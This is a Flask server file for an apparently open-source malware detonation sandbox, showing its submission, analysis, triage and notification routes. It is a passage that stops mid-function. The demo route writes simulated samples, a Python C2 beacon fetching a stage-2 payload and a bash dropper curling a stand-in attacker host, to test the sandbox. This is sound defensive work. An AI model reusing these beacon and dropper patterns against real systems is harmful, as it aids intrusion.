#!/usr/bin/env python3
"""
HeavyScan Tartarus — Air-Gapped Malware Detonation & Binary Reverse Engineering Sandbox (Server & API)
100% Open-Source, Self-Hosted, Managed Worker Queue, Air-Gapped Container Detonation + FakeNet PCAP,
Live Interactive Browser X11 Control, Archive Password Unpacking, Phishing Email (.eml/.msg) & URL Detonation,
Runtime Dropped Files, Video-Synced Process Tree, Hash-Only Threat Intel, Zero Trust & Telegram Integration,
Submission Diff Comparator, and MCP Server (HTTP JSON-RPC + stdio).
"""

import io
import os
import re
import sys
import json
import uuid
import time
import shutil
import sqlite3
import zipfile
import datetime
import threading
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import unquote
from flask import Flask, Response, request, jsonify, send_from_directory, send_file

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, BASE_DIR)

from engine.detonator import (
    run_complete_submission,
    generate_pdf_report,
    generate_ai_report,
    sanitize_obj,
    now_iso,
)
from engine.tartarus_similarity_and_exports import (
    build_enhanced_yara_rule,
    build_stix21_bundle,
    build_mitre_navigator_layer,
    build_sigma_rule_yaml,
    export_unified_sandbox_schema,
)
from engine.sandbox_runtime import (
    is_session_interactive_live,
    capture_live_xvfb_png,
    inject_live_interaction,
)
from engine.soc_integrations import (
    enforce_threatlocker_zt_policy,
    send_soc_notifications,
    compare_two_submissions,
)

DB_PATH = os.environ.get("TARTARUS_DB_PATH") or os.path.join(BASE_DIR, "data", "tartarus.db")
SUBMISSIONS_DIR = os.path.join(BASE_DIR, "data", "submissions")
CACHE_DIR = os.path.join(BASE_DIR, "data", "cache")
STATIC_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static")
SAMPLES_DIR = os.path.join(BASE_DIR, "samples")

app = Flask(__name__, static_folder=STATIC_DIR)
app.config["MAX_CONTENT_LENGTH"] = None
app.config["MAX_FORM_MEMORY_SIZE"] = None
app.config["MAX_FORM_PARTS"] = 10000

db_lock = threading.Lock()
MAX_WORKERS = max(1, min(8, int(os.environ.get("TARTARUS_MAX_WORKERS", "2"))))
detonation_executor = ThreadPoolExecutor(max_workers=MAX_WORKERS, thread_name_prefix="tartarus-detonator")


def get_db():
    conn = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=15)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL;")
    return conn


def init_db():
    os.makedirs(SUBMISSIONS_DIR, exist_ok=True)
    os.makedirs(SAMPLES_DIR, exist_ok=True)
    os.makedirs(CACHE_DIR, exist_ok=True)
    with db_lock:
        conn = get_db()
        cur = conn.cursor()

        cur.execute("""
        CREATE TABLE IF NOT EXISTS settings (
            key TEXT PRIMARY KEY,
            value TEXT NOT NULL
        )
        """)

        cur.execute("""
        CREATE TABLE IF NOT EXISTS submissions (
            task_id TEXT PRIMARY KEY,
            filename TEXT NOT NULL,
            target_os TEXT,
            artifact_family TEXT,
            sha256 TEXT,
            size_bytes INTEGER DEFAULT 0,
            status TEXT DEFAULT 'queued',
            stage TEXT DEFAULT 'Na fila para análise...',
            progress INTEGER DEFAULT 0,
            verdict TEXT DEFAULT 'PENDING',
            threat_score INTEGER DEFAULT 0,
            has_video INTEGER DEFAULT 0,
            has_pdf INTEGER DEFAULT 0,
            created_at TEXT,
            completed_at TEXT,
            work_dir TEXT
        )
        """)

        cur.execute("""
        CREATE TABLE IF NOT EXISTS similarity_index (
            task_id TEXT PRIMARY KEY,
            filename TEXT,
            sha256 TEXT,
            ssdeep TEXT,
            tlsh TEXT,
            imphash TEXT,
            bsim_tokens_json TEXT,
            verdict TEXT,
            malware_family TEXT,
            indexed_at TEXT
        )
        """)

        defaults = {
            "ai_provider": os.environ.get("TARTARUS_AI_PROVIDER", "ollama"),
            "ai_model": os.environ.get("TARTARUS_AI_MODEL", "qwen3-hermes:latest"),
            "ai_base_url": os.environ.get("TARTARUS_AI_BASE_URL", "http://127.0.0.1:11434"),
            "ai_api_key": os.environ.get("TARTARUS_AI_API_KEY", ""),
            "sandbox_duration_sec": os.environ.get("TARTARUS_DURATION_SEC", "11"),
            "enable_external_ti": "1",
            "vt_api_key": os.environ.get("VT_API_KEY", ""),
            "threatlocker_url": os.environ.get("THREATLOCKER_URL", "http://127.0.0.1:9443"),
            "auto_block_threatlocker": "0",
            "telegram_bot_token": os.environ.get("TELEGRAM_BOT_TOKEN", ""),
            "telegram_chat_id": os.environ.get("TELEGRAM_CHAT_ID", ""),
            "webhook_url": os.environ.get("TARTARUS_WEBHOOK_URL", ""),
        }
        for k, v in defaults.items():
            cur.execute("INSERT OR IGNORE INTO settings (key, value) VALUES (?, ?)", (k, v))

        conn.commit()
        conn.close()


def get_ai_config():
    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT key, value FROM settings")
        cfg = {r["key"]: r["value"] for r in cur.fetchall()}
        conn.close()
    return {
        "provider": cfg.get("ai_provider", "ollama"),
        "model": cfg.get("ai_model", "qwen3-hermes:latest"),
        "base_url": cfg.get("ai_base_url", "http://127.0.0.1:11434"),
        "api_key": cfg.get("ai_api_key", ""),
        "duration_sec": int(cfg.get("sandbox_duration_sec", "11") or "11"),
        "enable_external_ti": cfg.get("enable_external_ti", "1") != "0",
        "vt_api_key": cfg.get("vt_api_key", ""),
        "threatlocker_url": cfg.get("threatlocker_url", "http://127.0.0.1:9443"),
        "auto_block_threatlocker": cfg.get("auto_block_threatlocker", "0") == "1",
        "telegram_bot_token": cfg.get("telegram_bot_token", ""),
        "telegram_chat_id": cfg.get("telegram_chat_id", ""),
        "webhook_url": cfg.get("webhook_url", ""),
    }


def update_task_status(task_id, stage, pct):
    with db_lock:
        conn = get_db()
        conn.execute(
            "UPDATE submissions SET status = 'running', stage = ?, progress = ? WHERE task_id = ?",
            (stage, pct, task_id)
        )
        conn.commit()
        conn.close()


def worker_process_submission(task_id, file_path, filename, work_dir, force_reanalyze=False, archive_password="", url_target=""):
    try:
        ai_cfg = get_ai_config()
        result = run_complete_submission(
            task_id=task_id,
            file_path=file_path,
            filename=filename,
            work_dir=work_dir,
            ai_config=ai_cfg,
            status_callback=update_task_status,
            force_reanalyze=force_reanalyze,
            archive_password=archive_password,
            url_target=url_target,
        )
        fam_attr = ((result.get("tartarus_analysis") or {}).get("family_attribution") or {}).get("attributed_family")
        family_display = f"{result['file_meta']['artifact_family']} [{fam_attr}]" if fam_attr else result["file_meta"]["artifact_family"]
        final_filename = result["file_meta"].get("filename") or filename
        with db_lock:
            conn = get_db()
            conn.execute("""
                UPDATE submissions SET
                    filename = ?,
                    target_os = ?,
                    artifact_family = ?,
                    sha256 = ?,
                    size_bytes = ?,
                    status = 'completed',
                    stage = 'Análise Tartarus concluída!',
                    progress = 100,
                    verdict = ?,
                    threat_score = ?,
                    has_video = ?,
                    has_pdf = ?,
                    completed_at = ?
                WHERE task_id = ?
            """, (
                final_filename,
                result["file_meta"]["target_os"],
                family_display,
                result["hashes"]["sha256"],
                result["hashes"]["size_bytes"],
                result["scoring"]["verdict"],
                result["scoring"]["threat_score"],
                1 if result["dynamic"].get("video_recorded") else 0,
                1 if result.get("pdf_report") else 0,
                result["completed_at"],
                task_id
            ))
            conn.commit()
            conn.close()
    except Exception as e:
        with db_lock:
            conn = get_db()
            conn.execute(
                "UPDATE submissions SET status = 'failed', stage = ?, progress = 100 WHERE task_id = ?",
                (f"Erro na análise: {str(e)}", task_id)
            )
            conn.commit()
            conn.close()


def enqueue_detonation(task_id, file_path, filename, work_dir, force_reanalyze=False, archive_password="", url_target=""):
    detonation_executor.submit(
        worker_process_submission,
        task_id, file_path, filename, work_dir, force_reanalyze, archive_password, url_target
    )


def _safe_work_dir(task_id: str) -> str:
    safe_tid = os.path.basename(str(task_id).strip())
    if not safe_tid or safe_tid in (".", ".."):
        return ""
    base_real = os.path.realpath(SUBMISSIONS_DIR)
    cand = os.path.realpath(os.path.join(SUBMISSIONS_DIR, safe_tid))
    return cand if cand.startswith(base_real + os.sep) else ""


def _load_report_json(work_dir: str):
    rpath = os.path.join(work_dir, "report.json")
    if os.path.isfile(rpath):
        try:
            with open(rpath, "r", encoding="utf-8") as rf:
                return json.load(rf)
        except Exception:
            return None
    return None


def _resolve_target_binary_in_workdir(work_dir: str, db_filename: str) -> str:
    p1 = os.path.join(work_dir, db_filename)
    if os.path.isfile(p1):
        return p1
    # Check extracted_archive or artifacts/email_attachments if sample came from an encrypted archive or .eml
    for sub in ("extracted_archive", os.path.join("artifacts", "email_attachments")):
        p2 = os.path.join(work_dir, sub, db_filename)
        if os.path.isfile(p2):
            return p2
    # Fallback: first non-report file in work_dir
    skip = {"report.json", "report.md", "forensic_report.pdf", "session_recording.mp4", "session_keyframe.png",
            "strace_audit.log", "detonation_console.log", "detonate_runner.sh", "hud_right.sh", "network_traffic.pcap",
            "detection_rule.yar", "sigma_rule.yml", "stix21_bundle.json", "mitre_navigator_layer.json", "unified_sandbox_report.json"}
    if os.path.isdir(work_dir):
        for fn in os.listdir(work_dir):
            fp = os.path.join(work_dir, fn)
            if fn not in skip and os.path.isfile(fp):
                return fp
    return p1


# =====================================================================
# ROUTES
# =====================================================================

@app.route("/")
def index():
    return send_from_directory(STATIC_DIR, "index.html")


@app.route("/assets/<path:filename>")
def serve_assets(filename):
    return send_from_directory(os.path.join(STATIC_DIR, "assets"), filename)


@app.route("/vendor/<path:filename>")
def serve_vendor(filename):
    return send_from_directory(os.path.join(STATIC_DIR, "vendor"), filename)


@app.route("/api/submissions", methods=["GET"])
def api_list_submissions():
    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT * FROM submissions ORDER BY created_at DESC LIMIT 200")
        rows = [dict(r) for r in cur.fetchall()]
        conn.close()
    for r in rows:
        r["interactive_live"] = is_session_interactive_live(r["task_id"])
    return jsonify({"submissions": rows})


@app.route("/api/events")
def api_sse_events():
    def event_stream():
        last_digest = None
        started = time.time()
        while time.time() - started < 45:
            try:
                conn = get_db()
                cur = conn.cursor()
                cur.execute("SELECT * FROM submissions ORDER BY created_at DESC LIMIT 200")
                rows = [dict(r) for r in cur.fetchall()]
                conn.close()
                for r in rows:
                    r["interactive_live"] = is_session_interactive_live(r["task_id"])

                digest = json.dumps(
                    [(r["task_id"], r["status"], r["progress"], r["stage"], r["verdict"], r["threat_score"], r["interactive_live"]) for r in rows],
                    ensure_ascii=False
                )
                if digest != last_digest:
                    last_digest = digest
                    payload = json.dumps({"submissions": rows}, ensure_ascii=False)
                    yield f"data: {payload}\n\n"
                else:
                    yield ": heartbeat\n\n"
            except GeneratorExit:
                break
            except Exception:
                yield ": heartbeat\n\n"
            time.sleep(1.2)

    return Response(event_stream(), headers={
        "Content-Type": "text/event-stream",
        "Cache-Control": "no-cache",
        "X-Accel-Buffering": "no",
    })


@app.route("/api/submit-raw", methods=["POST"])
def api_submit_raw():
    raw_name = request.headers.get("X-File-Name") or request.args.get("filename") or "uploaded_artifact.bin"
    archive_pw = unquote(request.headers.get("X-Archive-Password") or request.args.get("password") or "")
    force_reanalyze = request.args.get("force") == "1"
    try:
        safe_name = os.path.basename(unquote(raw_name)).strip() or "uploaded_artifact.bin"
    except Exception:
        safe_name = "uploaded_artifact.bin"

    task_id = f"task-{ datetime.datetime.now().strftime('%Y%m%d-%H%M%S') }-{uuid.uuid4().hex[:6]}"
    work_dir = os.path.join(SUBMISSIONS_DIR, task_id)
    os.makedirs(work_dir, exist_ok=True)
    saved_path = os.path.join(work_dir, safe_name)

    total_written = 0
    with open(saved_path, "wb") as out_f:
        while True:
            chunk = request.stream.read(262144)
            if not chunk:
                break
            out_f.write(chunk)
            total_written += len(chunk)

    if total_written == 0:
        shutil.rmtree(work_dir, ignore_errors=True)
        return jsonify({"error": "Arquivo vazio recebido (0 bytes)."}), 400

    with db_lock:
        conn = get_db()
        conn.execute("""
            INSERT INTO submissions
            (task_id, filename, target_os, artifact_family, sha256, size_bytes, status, stage, progress, verdict, threat_score, has_video, has_pdf, created_at, work_dir)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
        """, (
            task_id, safe_name, "Na fila...", "Aguardando slot de detonação...", "",
            total_written, "queued", "Na fila gerenciada para detonação isolada...", 3,
            "ANALYZING", 0, 0, 0, now_iso(), work_dir
        ))
        conn.commit()
        conn.close()

    enqueue_detonation(task_id, saved_path, safe_name, work_dir, force_reanalyze, archive_password=archive_pw)
    return jsonify({"ok": True, "tasks": [{"task_id": task_id, "filename": safe_name, "size_bytes": total_written}]})


@app.route("/api/submit", methods=["POST"])
def api_submit_files():
    uploaded_files = request.files.getlist("files")
    if not uploaded_files and "file" in request.files:
        uploaded_files = [request.files["file"]]

    if not uploaded_files:
        return jsonify({"error": "Nenhum arquivo enviado."}), 400

    force_reanalyze = request.args.get("force") == "1" or request.form.get("force") == "1"
    archive_pw = request.form.get("password") or request.args.get("password") or ""
    created_tasks = []
    for f in uploaded_files:
        if not f.filename:
            continue
        safe_name = os.path.basename(f.filename)
        task_id = f"task-{ datetime.datetime.now().strftime('%Y%m%d-%H%M%S') }-{uuid.uuid4().hex[:6]}"
        work_dir = os.path.join(SUBMISSIONS_DIR, task_id)
        os.makedirs(work_dir, exist_ok=True)
        saved_path = os.path.join(work_dir, safe_name)
        f.save(saved_path)

        with db_lock:
            conn = get_db()
            conn.execute("""
                INSERT INTO submissions
                (task_id, filename, target_os, artifact_family, sha256, size_bytes, status, stage, progress, verdict, threat_score, has_video, has_pdf, created_at, work_dir)
                VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
            """, (
                task_id, safe_name, "Na fila...", "Aguardando slot de detonação...", "",
                os.path.getsize(saved_path), "queued", "Na fila gerenciada para detonação isolada...", 3,
                "ANALYZING", 0, 0, 0, now_iso(), work_dir
            ))
            conn.commit()
            conn.close()

        enqueue_detonation(task_id, saved_path, safe_name, work_dir, force_reanalyze, archive_password=archive_pw)
        created_tasks.append({"task_id": task_id, "filename": safe_name})

    return jsonify({"ok": True, "tasks": created_tasks})


@app.route("/api/submit-url", methods=["POST"])
def api_submit_url():
    """Submits a suspicious HTTP/HTTPS URL for live TLS/DOM reconnaissance, payload capture & sandbox detonation."""
    data = request.get_json(force=True) or {}
    target_url = (data.get("url") or "").strip()
    if not target_url:
        return jsonify({"error": "URL não informada."}), 400

    task_id = f"task-{ datetime.datetime.now().strftime('%Y%m%d-%H%M%S') }-{uuid.uuid4().hex[:6]}"
    work_dir = os.path.join(SUBMISSIONS_DIR, task_id)
    os.makedirs(work_dir, exist_ok=True)
    placeholder_path = os.path.join(work_dir, "url_target.txt")
    with open(placeholder_path, "w", encoding="utf-8") as pf:
        pf.write(target_url)

    display_name = re.sub(r"^https?://", "", target_url)[:64]
    with db_lock:
        conn = get_db()
        conn.execute("""
            INSERT INTO submissions
            (task_id, filename, target_os, artifact_family, sha256, size_bytes, status, stage, progress, verdict, threat_score, has_video, has_pdf, created_at, work_dir)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
        """, (
            task_id, display_name, "Web / HTTP(S)", "Live URL Detonation", "",
            len(target_url), "queued", "Iniciando reconhecimento e detonação de URL...", 4,
            "ANALYZING", 0, 0, 0, now_iso(), work_dir
        ))
        conn.commit()
        conn.close()

    enqueue_detonation(task_id, placeholder_path, display_name, work_dir, False, url_target=target_url)
    return jsonify({"ok": True, "task_id": task_id, "url": target_url})


@app.route("/api/submit-demo", methods=["POST"])
def api_submit_demo():
    data = request.get_json(force=True) or {}
    demo_type = data.get("type", "linux_elf_agent")

    task_id = f"task-{ datetime.datetime.now().strftime('%Y%m%d-%H%M%S') }-{uuid.uuid4().hex[:6]}"
    work_dir = os.path.join(SUBMISSIONS_DIR, task_id)
    os.makedirs(work_dir, exist_ok=True)

    if demo_type == "suspicious_beacon_py":
        filename = "cobalt_beacon_simulator.py"
        saved_path = os.path.join(work_dir, filename)
        with open(saved_path, "w", encoding="utf-8") as sf:
            sf.write("""#!/usr/bin/env python3
# Simulated C2 Beacon, Dropper & Discovery Sample for HeavyScan Tartarus + FakeNet Testing
import os, sys, time, urllib.request
C2_URL = "http://198.51.100.200:8443/stage2/beacon.bin"
ENCODED_CFG = "aHR0cHM6Ly9jMi1iZWFjb24uZXZpbC1zaW11bGF0aW9uLmV4YW1wbGUvYXBpL3YxL2NoZWNraW4="
REG_PERSIST = "HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Updater"
MUTEX_NAME = "Global\\\\AsyncRAT_Canary_Mutex_01"
print("[*] Starting Stage-1 Beacon Simulator inside Air-Gapped FakeNet...")
with open("dropped_stage2_canary.cfg", "w") as df:
    df.write("C2_ACTIVE=1\\nBEACON_INTERVAL=15\\nTARGET=" + C2_URL + "\\n")
try:
    resp = urllib.request.urlopen(C2_URL, timeout=2).read().decode()
    print("[+] FakeNet C2 Response captured:", resp[:80])
except Exception as e:
    print("[*] C2 probe notice:", e)
print("[+] Simulation complete (Safe Canary Sample).")
""")
        os.chmod(saved_path, 0o755)
    elif demo_type == "linux_elf_binary":
        filename = "elf_recon_probe.elf"
        saved_path = os.path.join(work_dir, filename)
        demo_src = "/usr/bin/file" if os.path.isfile("/usr/bin/file") else "/usr/bin/id"
        shutil.copy2(demo_src, saved_path)
    else:
        filename = "suspicious_installer_dropper.sh"
        saved_path = os.path.join(work_dir, filename)
        with open(saved_path, "w", encoding="utf-8") as sf:
            sf.write("""#!/usr/bin/env bash
echo "[*] Dropper Installer v2.4 initializing..."
echo "[*] Target C2: https://c2-telemetry.evil-simulation.example/gate.php"
echo "PAYLOAD_STUB=canary_dropper_v2" > dropped_installer_payload.dat
curl -s -m 2 http://c2-telemetry.evil-simulation.example/gate.php || true
echo "[+] Installer execution finished."
""")
        os.chmod(saved_path, 0o755)

    with db_lock:
        conn = get_db()
        conn.execute("""
            INSERT INTO submissions
            (task_id, filename, target_os, artifact_family, sha256, size_bytes, status, stage, progress, verdict, threat_score, has_video, has_pdf, created_at, work_dir)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
        """, (
            task_id, filename, "Detectando...", "Analisando...", "",
            os.path.getsize(saved_path), "queued", "Iniciando detonação de demonstração...", 5,
            "ANALYZING", 0, 0, 0, now_iso(), work_dir
        ))
        conn.commit()
        conn.close()

    enqueue_detonation(task_id, saved_path, filename, work_dir, False)
    return jsonify({"ok": True, "task_id": task_id, "filename": filename})


@app.route("/api/submission/<task_id>/live-frame", methods=["GET"])
def api_get_live_xvfb_frame(task_id):
    """Streams live PNG screen captures from the isolated Xvfb display while the detonation is running."""
    png_bytes = capture_live_xvfb_png(task_id)
    if png_bytes:
        return Response(png_bytes, mimetype="image/png", headers={"Cache-Control": "no-store, max-age=0"})
    work_dir = _safe_work_dir(task_id)
    kf = os.path.join(work_dir, "session_keyframe.png") if work_dir else ""
    if kf and os.path.isfile(kf):
        return send_file(kf, mimetype="image/png", max_age=0)
    return jsonify({"error": "Frame ao vivo ainda não disponível"}), 404


@app.route("/api/submission/<task_id>/interact", methods=["POST"])
def api_interact_live_session(task_id):
    """Injects mouse clicks, movements, or keystrokes directly into the isolated Xvfb display."""
    payload = request.get_json(force=True) or {}
    res = inject_live_interaction(task_id, payload)
    return jsonify(res), (200 if res.get("ok") else 400)


@app.route("/api/submission/<task_id>/pcap", methods=["GET"])
def api_get_pcap(task_id):
    work_dir = _safe_work_dir(task_id)
    pcap_path = os.path.join(work_dir, "network_traffic.pcap") if work_dir else ""
    if not pcap_path or not os.path.isfile(pcap_path):
        return jsonify({"error": "Captura PCAP não disponível para esta submissão"}), 404
    return send_file(pcap_path, mimetype="application/vnd.tcpdump.pcap", as_attachment=True, download_name=f"{task_id}_fakenet.pcap")


@app.route("/api/submission/<task_id>/dropped/<path:dropped_name>", methods=["GET"])
def api_download_dropped_file(task_id, dropped_name):
    """Downloads a runtime dropped file packaged inside a quarantined `.zip` archive for analyst safety."""
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    safe_df = os.path.basename(dropped_name)
    df_path = os.path.join(work_dir, "dropped_files", safe_df)
    if not os.path.isfile(df_path):
        return jsonify({"error": "Arquivo dropado não encontrado"}), 404

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.write(df_path, arcname=safe_df)
    buf.seek(0)
    return send_file(buf, mimetype="application/zip", as_attachment=True, download_name=f"quarantine_{safe_df}.zip")


@app.route("/api/submission/<task_id>/detonate-dropped", methods=["POST"])
def api_detonate_dropped_child(task_id):
    """1-Click child payload detonation from a runtime dropped file or carved overlay/attachment."""
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400
    body = request.get_json(force=True) or {}
    safe_df = os.path.basename(str(body.get("filename") or ""))
    if not safe_df:
        return jsonify({"error": "Nome do arquivo filho ausente"}), 400

    candidates = [
        os.path.join(work_dir, "dropped_files", safe_df),
        os.path.join(work_dir, "artifacts", safe_df),
        os.path.join(work_dir, "artifacts", "email_attachments", safe_df),
    ]
    src_child = next((p for p in candidates if os.path.isfile(p)), None)
    if not src_child:
        return jsonify({"error": "Arquivo filho não encontrado em disco"}), 404

    new_tid = f"task-{ datetime.datetime.now().strftime('%Y%m%d-%H%M%S') }-{uuid.uuid4().hex[:6]}"
    new_wdir = os.path.join(SUBMISSIONS_DIR, new_tid)
    os.makedirs(new_wdir, exist_ok=True)
    dst_child = os.path.join(new_wdir, safe_df)
    shutil.copy2(src_child, dst_child)

    with db_lock:
        conn = get_db()
        conn.execute("""
            INSERT INTO submissions
            (task_id, filename, target_os, artifact_family, sha256, size_bytes, status, stage, progress, verdict, threat_score, has_video, has_pdf, created_at, work_dir)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
        """, (
            new_tid, safe_df, "Child Payload...", f"Dropped by {task_id[-6:]}", "",
            os.path.getsize(dst_child), "queued", f"Detonando payload filho de {task_id}...", 4,
            "ANALYZING", 0, 0, 0, now_iso(), new_wdir
        ))
        conn.commit()
        conn.close()

    enqueue_detonation(new_tid, dst_child, safe_df, new_wdir, False)
    return jsonify({"ok": True, "task_id": new_tid, "filename": safe_df, "parent_task_id": task_id})


@app.route("/api/submission/<task_id>/threatlocker", methods=["POST"])
def api_enforce_threatlocker(task_id):
    """Enforces `blocked`, `allowed`, or `ringfenced` SHA-256 policy on ThreatLocker Zero Trust Control Plane."""
    work_dir = _safe_work_dir(task_id)
    telemetry = _load_report_json(work_dir) if work_dir else None
    if not telemetry:
        return jsonify({"error": "Relatório da submissão não encontrado"}), 404
    body = request.get_json(force=True) or {}
    action = body.get("action", "blocked")
    cfg = get_ai_config()
    res = enforce_threatlocker_zt_policy(telemetry, status_action=action, tl_base_url=cfg.get("threatlocker_url", "http://127.0.0.1:9443"))
    telemetry["threatlocker_enforcement"] = res
    with open(os.path.join(work_dir, "report.json"), "w", encoding="utf-8") as rf:
        json.dump(telemetry, rf, ensure_ascii=False, indent=2)
    return jsonify(res), (200 if res.get("ok") else 502)


@app.route("/api/submission/<task_id>/notify", methods=["POST"])
def api_send_notification(task_id):
    """Sends executive alert + Forensic PDF Report to configured Telegram / SOC Webhook."""
    work_dir = _safe_work_dir(task_id)
    telemetry = _load_report_json(work_dir) if work_dir else None
    if not telemetry:
        return jsonify({"error": "Relatório da submissão não encontrado"}), 404
    cfg = get_ai_config()
    pdf_p = os.path.join(work_dir, "forensic_report.pdf")
    res = send_soc_notifications(
        telemetry,
        pdf_path=pdf_p if os.path.isfile(pdf_p) else None,
        telegram_bot_token=cfg.get("telegram_bot_token", ""),
        telegram_chat_id=cfg.get("telegram_chat_id", ""),
        webhook_url=cfg.get("webhook_url", ""),
    )
    return jsonify(res)


@app.route("/api/diff", methods=["GET"])
def api_diff_submissions():
    """Compares two submissions (`?task_a=...&task_b=...`) returning structural, ssdeep/TLSH, IOC, and capa/MITRE deltas."""
    ta = request.args.get("task_a", "").strip()
    tb = request.args.get("task_b", "").strip()
    dir_a = _safe_work_dir(ta)
    dir_b = _safe_work_dir(tb)
    if not dir_a or not dir_b:
        return jsonify({"error": "Informe task_a e task_b válidos."}), 400
    rep_a = _load_report_json(dir_a)
    rep_b = _load_report_json(dir_b)
    if not rep_a or not rep_b:
        return jsonify({"error": "Ambas as submissões precisam estar concluídas para comparação."}), 404
    return jsonify(compare_two_submissions(rep_a, rep_b))


@app.route("/api/mcp", methods=["POST"])
def api_mcp_jsonrpc():
    """HTTP JSON-RPC 2.0 MCP Server endpoint for AI Agents (Claude Code / Antigravity / Hermes Agent)."""
    from mcp_server import handle_jsonrpc_message
    msg = request.get_json(force=True) or {}
    resp = handle_jsonrpc_message(msg)
    if resp is None:
        return "", 204
    return jsonify(resp)


@app.route("/api/submission/<task_id>/reanalyze", methods=["POST"])
def api_reanalyze_submission(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir or not os.path.isdir(work_dir):
        return jsonify({"error": "Submissão não encontrada"}), 404

    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT filename FROM submissions WHERE task_id = ?", (task_id,))
        row = cur.fetchone()
        if not row:
            conn.close()
            return jsonify({"error": "Submissão não encontrada"}), 404
        filename = row["filename"]
        file_path = _resolve_target_binary_in_workdir(work_dir, filename)
        if not os.path.isfile(file_path):
            conn.close()
            return jsonify({"error": "Artefato original não encontrado no diretório da tarefa"}), 404

        conn.execute(
            "UPDATE submissions SET status = 'queued', stage = 'Reanálise forçada na fila (ignorando cache SHA-256)...', progress = 5, verdict = 'ANALYZING' WHERE task_id = ?",
            (task_id,)
        )
        conn.commit()
        conn.close()

    enqueue_detonation(task_id, file_path, os.path.basename(file_path), work_dir, True)
    return jsonify({"ok": True, "task_id": task_id})


@app.route("/api/submission/<task_id>/hex", methods=["GET"])
def api_get_hex_chunk(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400

    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT filename FROM submissions WHERE task_id = ?", (task_id,))
        row = cur.fetchone()
        conn.close()
    if not row:
        return jsonify({"error": "Submissão não encontrada"}), 404

    target_file = _resolve_target_binary_in_workdir(work_dir, row["filename"])
    if not os.path.isfile(target_file):
        return jsonify({"error": "Binário não encontrado em disco"}), 404

    raw_off = (request.args.get("offset") or "0").strip()
    try:
        offset = int(raw_off, 16) if raw_off.lower().startswith("0x") else int(raw_off)
    except ValueError:
        offset = 0
    try:
        length = int(request.args.get("length") or "4096")
    except ValueError:
        length = 4096

    length = max(64, min(16384, length))
    total_size = os.path.getsize(target_file)
    offset = max(0, min(offset, max(0, total_size - 1)))
    offset = (offset // 16) * 16

    with open(target_file, "rb") as bf:
        bf.seek(offset)
        chunk = bf.read(length)

    lines = []
    for i in range(0, len(chunk), 16):
        sub = chunk[i:i + 16]
        hex_cols = " ".join(f"{b:02x}" for b in sub)
        ascii_cols = "".join(chr(b) if 32 <= b <= 126 else "." for b in sub)
        lines.append(f"{offset + i:08x}  {hex_cols:<47}  |{ascii_cols}|")

    return jsonify({
        "offset": offset,
        "offset_hex": f"0x{offset:x}",
        "returned_bytes": len(chunk),
        "total_size": total_size,
        "has_prev": offset > 0,
        "has_next": (offset + len(chunk)) < total_size,
        "hexdump": "\n".join(lines),
    })


@app.route("/api/submission/<task_id>/triage", methods=["POST"])
def api_update_triage_and_notes(task_id):
    work_dir = _safe_work_dir(task_id)
    if not work_dir:
        return jsonify({"error": "ID inválido"}), 400

    telemetry = _load_report_json(work_dir)
    if not telemetry:
        return jsonify({"error": "Relatório JSON não encontrado"}), 404

    body = request.get_json(force=True) or {}
    notes = telemetry.setdefault("analyst_notes", [])
    func_triage = telemetry.setdefault("function_triage", {})

    if body.get("note"):
        notes.append({
            "category": body.get("category", "hypothesis"),
            "content": str(body["note"]).strip()[:1200],
            "created_at": now_iso(),
        })

    if body.get("function_name") and body.get("flag"):
        fn_name = str(body["function_name"])
        flag_val = str(body["flag"]).upper()
        func_triage[fn_name] = flag_val
        notes.append({
            "category": "function_triage",
            "content": f"Analista marcou a função `{fn_name}` como `{flag_val}`.",
            "created_at": now_iso(),
        })

    regenerated = False
    if body.get("regenerate_ai"):
        ai_cfg = get_ai_config()
        ai_rep = sanitize_obj(generate_ai_report(telemetry, ai_cfg))
        telemetry["ai_report"] = ai_rep
        with open(os.path.join(work_dir, "report.md"), "w", encoding="utf-8") as mf:
            mf.write(ai_rep.get("markdown", ""))
        generate_pdf_report(telemetry, os.path.join(work_dir, "forensic_report.pdf"))
        regenerated = True

    with open(os.path.join(work_dir, "report.json"), "w", encoding="utf-8") as rf:
        json.dump(telemetry, rf, ensure_ascii=False, indent=2)

    return jsonify({
        "ok": True,
        "analyst_notes": telemetry["analyst_notes"],
        "function_triage": telemetry["function_triage"],
        "regenerated_ai": regenerated,
    })


@app.route("/api/submission/<task_id>", methods=["GET"])
def api_get_submission(task_id):
    with db_lock:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("SELECT * FROM submissions WHERE task_id = ?", (task_id,))
        row = cur.fetchone()
        conn.close()

    if not row:
        return jsonify({"error": "Submissão não encontrada"}), 404

    meta = dict(row)
    meta["interactive_live"] = is_session_interactive_live(task_id)
    report_data = _load_report_json(meta["work_dir"])
    return jsonify({"submission": meta, "report": report_data})


@app.route("/api/submission/<task_id>", methods=["DELETE"])
@app.route("/api/submission/<task_id>/delete", methods=["POST", "DELETE"])
def api_delete_submission(task_id):
    safe_tid = os.path.basename(str(task_id).strip())
    if not safe_tid or safe_tid in (".", ".."):
        return jsonify({"error": "ID de submissão inválido"}), 400

    dirs_to_remove = set()
    sub_base_real = os.path.realpath(SUBMISSIONS_DIR)
